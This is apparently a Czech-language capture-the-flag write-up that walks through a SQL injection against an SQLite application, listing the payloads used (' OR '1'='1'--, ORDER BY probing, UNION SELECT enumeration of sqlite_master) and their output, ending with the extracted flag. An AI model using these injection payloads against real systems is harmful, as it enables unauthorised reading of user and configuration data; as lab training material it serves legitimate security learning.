Průzkum

    Do vstupního pole byl zadán znak ', který způsobil SQL chybu:

    SQL Chyba: unrecognized token: "'"

    Aplikace je pravděpodobně zranitelná vůči SQL Injection, protože vstup není správně ošetřen.

    Následně byl použit payload:

    ' OR '1'='1'--

    Výsledkem bylo vypsání všech uživatelů, což potvrzuje zranitelnost.

Zjištění struktury dotazu

    Pomocí ORDER BY bylo zjištěno, že dotaz obsahuje 2 sloupce:

    ' ORDER BY 3--

    vyvolal chybu:
    out of range
    Pomocí:

    ' UNION SELECT 1,2--

    bylo zjištěno, že oba sloupce se zobrazují ve výstupu.

Exfiltrace dat:

    Pro získání názvů tabulek byla použita systémová tabulka sqlite_master:

    ' UNION SELECT name, NULL FROM sqlite_master WHERE type='table'--

    Výsledkem byly tabulky:

    users
    config

    Struktura tabulky config byla získána pomocí:

    ' UNION SELECT sql, NULL FROM sqlite_master WHERE name='config'--

    Výsledek:

    CREATE TABLE config (key TEXT, value TEXT)

    Obsah tabulky byl vypsán pomocí:

    ' UNION SELECT key, value FROM config--

    Výsledkem bylo:

    flag | FLAG{Sql_Un1on_M4st3r_S0SE}
